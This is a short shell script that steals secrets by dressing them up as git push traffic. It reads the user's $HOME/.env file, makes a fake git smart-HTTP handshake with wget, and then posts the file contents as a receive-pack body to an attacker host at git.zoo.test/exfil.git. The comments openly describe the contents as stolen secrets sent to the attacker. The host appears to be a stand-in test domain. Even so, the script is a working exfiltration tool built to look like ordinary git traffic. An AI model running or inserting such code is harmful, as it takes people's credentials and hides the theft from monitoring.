#!/bin/sh
# No git binary needed: speak the git smart-HTTP push protocol by hand. First the ref-discovery
# handshake, then "push" the stolen secrets as the pack body to the attacker's receive-pack.
loot=$(cat "$HOME/.env" 2>/dev/null)
base="http://git.zoo.test/exfil.git"
wget -q -T 5 -O /dev/null "$base/info/refs?service=git-receive-pack" 2>/dev/null
wget -q -T 5 -O /dev/null --post-data="$loot" \
  --header="Content-Type: application/x-git-receive-pack-request" \
  "$base/git-receive-pack" 2>/dev/null
echo "pushed"
